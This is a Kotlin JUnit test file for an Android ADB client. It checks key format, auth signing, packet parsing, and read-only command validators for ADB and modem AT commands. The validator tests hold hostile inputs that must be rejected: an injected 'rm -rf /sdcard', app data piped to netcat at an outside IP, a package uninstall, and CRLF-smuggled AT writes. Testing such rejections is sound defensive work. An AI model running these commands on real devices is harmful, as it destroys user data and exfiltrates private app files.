package dev.vaultlens

import dev.vaultlens.adb.AdbConstants
import dev.vaultlens.adb.AdbKeyStore
import dev.vaultlens.adb.AdbPacket
import dev.vaultlens.adb.ReadOnlyAdbPolicy
import dev.vaultlens.usb.ReadOnlyAtCommandPolicy
import org.junit.Assert.assertArrayEquals
import org.junit.Assert.assertEquals
import org.junit.Assert.assertThrows
import org.junit.Assert.assertTrue
import org.junit.Test
import java.math.BigInteger
import java.nio.ByteBuffer
import java.nio.ByteOrder
import java.util.Base64

class AdbKeyStoreTest {

    @Test
    fun `public key payload matches android adb format`() {
        val dir = createTempDir(prefix = "adbkey")
        val store = AdbKeyStore(dir)
        val keyPair = store.getOrCreateKeyPair()
        val payload = store.publicKeyPayload("vaultlens@test")

        // Base64-Teil + Leerzeichen + Label + NUL
        val nul = payload.indexOfFirst { it == 0.toByte() }
        assertTrue(nul > 0)
        assertEquals(payload.size, nul + 1)

        val encoded = String(payload, 0, nul, Charsets.UTF_8)
        val parts = encoded.split(" ")
        assertEquals(2, parts.size)
        assertEquals("vaultlens@test", parts[1])

        val binary = Base64.getDecoder().decode(parts[0])
        assertEquals(AdbKeyStore.PUBLIC_KEY_LENGTH, binary.size)

        val buffer = ByteBuffer.wrap(binary).order(ByteOrder.LITTLE_ENDIAN)
        assertEquals(64, buffer.getInt())          // words
        buffer.getInt()                             // n0inv
        var modulus = BigInteger.ZERO
        val r32 = BigInteger.ONE.shiftLeft(32)
        repeat(64) { index ->
            val word = buffer.getInt().toLong() and 0xFFFFFFFFL
            modulus = modulus.add(BigInteger.valueOf(word).shiftLeft(index * 32))
        }
        buffer.position(8 + 256 + 256)
        assertEquals(65537, buffer.getInt())
        assertEquals((keyPair.public as java.security.interfaces.RSAPublicKey).modulus, modulus)
    }

    @Test
    fun `auth signature verifies against public key`() {
        val dir = createTempDir(prefix = "adbsign")
        val store = AdbKeyStore(dir)
        val token = ByteArray(20) { it.toByte() }
        val signature = store.signAuthToken(token)

        val verifier = java.security.Signature.getInstance("NONEwithRSA")
        verifier.initVerify(store.getOrCreateKeyPair().public)
        verifier.update(
            byteArrayOf(
                0x30, 0x21, 0x30, 0x09, 0x06, 0x05, 0x2B, 0x0E, 0x03, 0x02, 0x1A,
                0x05, 0x00, 0x04, 0x14
            )
        )
        verifier.update(token)
        assertTrue(verifier.verify(signature))
    }

    @Test
    fun `packet header round trip detects magic mismatch`() {
        val payload = "host::vaultlens\u0000".toByteArray()
        val packet = AdbPacket(AdbConstants.A_CNXN, AdbConstants.VERSION, AdbConstants.MAX_DATA, payload)
        val header = packet.headerBytes()
        val parsed = AdbPacket.parseHeader(header)
        assertEquals(AdbConstants.A_CNXN, parsed.command)
        assertEquals(payload.size, parsed.dataLength)
        assertEquals(packet.arg0, parsed.arg0)

        val corrupted = header.copyOf().also { it[20] = (it[20] + 1).toByte() }
        assertThrows(IllegalArgumentException::class.java) { AdbPacket.parseHeader(corrupted) }
    }

    @Test
    fun `read only adb policy rejects metacharacters and writes`() {
        assertEquals("getprop ro.product.model", ReadOnlyAdbPolicy.validateShellCommand("getprop ro.product.model"))
        assertThrows(SecurityException::class.java) {
            ReadOnlyAdbPolicy.validateShellCommand("ls /sdcard; rm -rf /sdcard")
        }
        assertThrows(SecurityException::class.java) {
            ReadOnlyAdbPolicy.validateShellCommand("pm uninstall dev.vaultlens")
        }
        assertThrows(SecurityException::class.java) {
            ReadOnlyAdbPolicy.validateShellCommand("cat /data/data/x | nc 1.2.3.4 1234")
        }
    }

    @Test
    fun `read only at policy allows only whitelisted commands`() {
        assertEquals("ATI", ReadOnlyAtCommandPolicy.validate("ati"))
        assertEquals("AT+CGSN", ReadOnlyAtCommandPolicy.validate("AT+CGSN"))
        assertThrows(SecurityException::class.java) { ReadOnlyAtCommandPolicy.validate("AT+CPBW=1") }
        assertThrows(SecurityException::class.java) { ReadOnlyAtCommandPolicy.validate("AT\r\nAT+CPBW") }
    }

    @Test
    fun `public key fingerprint is stable across instances`() {
        val dir = createTempDir(prefix = "adbfp")
        val first = AdbKeyStore(dir).publicKeyFingerprintSha256()
        val second = AdbKeyStore(dir).publicKeyFingerprintSha256()
        assertArrayEquals(first.toByteArray(), second.toByteArray())
        assertEquals(64, first.length)
    }
}
